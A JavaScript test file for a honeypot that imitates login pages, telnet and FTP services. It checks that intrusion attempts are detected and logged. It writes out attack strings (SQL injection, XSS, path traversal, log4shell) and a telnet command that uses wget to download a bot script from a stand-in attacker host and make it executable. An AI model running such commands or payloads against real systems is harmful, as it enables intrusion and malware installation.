// 自動測試:啟動陷阱,假裝自己是駭客去踩每一個陷阱
const assert = require('assert');
const net = require('net');
const os = require('os');
const path = require('path');
const fs = require('fs');

const logFile = path.join(os.tmpdir(), `trap-test-${process.pid}.jsonl`);
const { start, detect } = require('./server');
const trap = start({ httpPort: 3871, telnetPort: 3872, ftpPort: 3873, logFile, dashPath: '/dash', dashPassword: 'pw123', tarpitSeconds: 0, quiet: true });
const base = 'http://localhost:3871';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// 用 TCP 連線,依序送出每一行,收集所有回覆
function tcp(port, lines, gap = 300) {
  return new Promise((resolve) => {
    const s = net.connect(port, 'localhost');
    let out = '';
    s.on('data', (d) => (out += d.toString('latin1')));
    s.on('close', () => resolve(out));
    (async () => {
      await sleep(200);
      for (const [l, wait] of lines) { s.write(l + '\r\n'); await sleep(wait ?? gap); }
      s.end();
    })();
  });
}

(async () => {
  // 偵測
  assert.deepStrictEqual(detect("/?id=1' OR '1'='1"), ['sql-injection']);
  assert.ok(detect('/?q=<script>alert(1)</script>').includes('xss'));
  assert.ok(detect('/../../etc/passwd').includes('path-traversal'));
  assert.ok(detect('${jndi:ldap://x/a}').includes('log4shell'));
  assert.deepStrictEqual(detect('/products?page=2'), []);

  // HTTP:假登入頁
  let r = await fetch(base + '/wp-login.php');
  assert.strictEqual(r.status, 200);
  assert.match(await r.text(), /password/i);
  r = await fetch(base + '/admin/', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: 'username=admin&password=hunter2' });
  assert.match(await r.text(), /incorrect/);
  assert.ok(trap.events.some((e) => e.type === 'login' && e.user === 'admin' && e.pass === 'hunter2'));

  // 假 .env 帶有誘餌金鑰
  r = await fetch(base + '/.env');
  const envText = await r.text();
  assert.ok(envText.includes(trap.CANARY.aws));
  assert.ok(trap.events.some((e) => e.type === 'bait-file' && e.path === '/.env'));

  // 攻擊特徵
  await fetch(base + "/search?q=1'%20UNION%20SELECT%20password%20FROM%20users--");
  assert.ok(trap.events.some((e) => e.type === 'attack' && e.tags.includes('sql-injection')));

  // 監控台要密碼
  r = await fetch(base + '/dash');
  assert.strictEqual(r.status, 401);
  const auth = { Authorization: 'Basic ' + Buffer.from('admin:pw123').toString('base64') };
  r = await fetch(base + '/dash', { headers: auth });
  assert.strictEqual(r.status, 200);
  r = await fetch(base + '/dash/api/events', { headers: auth });
  const data = await r.json();
  assert.ok(data.stats.logins >= 1);

  // Telnet:弱密碼 → 假終端機 → 指令被記錄
  const tOut = await tcp(3872, [['root'], ['root', 2500], ['whoami'], ['cd /tmp; wget http://evil.example/bot.sh; chmod +x bot.sh', 9000], ['exit']]);
  assert.match(tOut, /login:/);
  assert.match(tOut, /Welcome to Ubuntu/);
  assert.match(tOut, /unable to resolve host address 'evil\.example'/);
  assert.ok(trap.events.some((e) => e.service === 'telnet' && e.type === 'login' && e.user === 'root' && e.pass === 'root'));
  assert.ok(trap.events.some((e) => e.type === 'command' && e.cmd.includes('wget http://evil.example/bot.sh')));

  // FTP
  const fOut = await tcp(3873, [['USER anonymous'], ['PASS guest@', 2500], ['QUIT']]);
  assert.match(fOut, /220/);
  assert.match(fOut, /530 Login incorrect/);
  assert.ok(trap.events.some((e) => e.service === 'ftp' && e.type === 'login' && e.user === 'anonymous' && e.pass === 'guest@'));

  // 紀錄有寫進檔案
  await sleep(200);
  assert.ok(fs.readFileSync(logFile, 'utf8').split('\n').length > 5);

  console.log('✅ 全部測試通過');
  trap.close();
  fs.rmSync(logFile, { force: true });
  process.exit(0);
})().catch((e) => { console.error('❌', e); fs.rmSync(logFile, { force: true }); process.exit(1); });
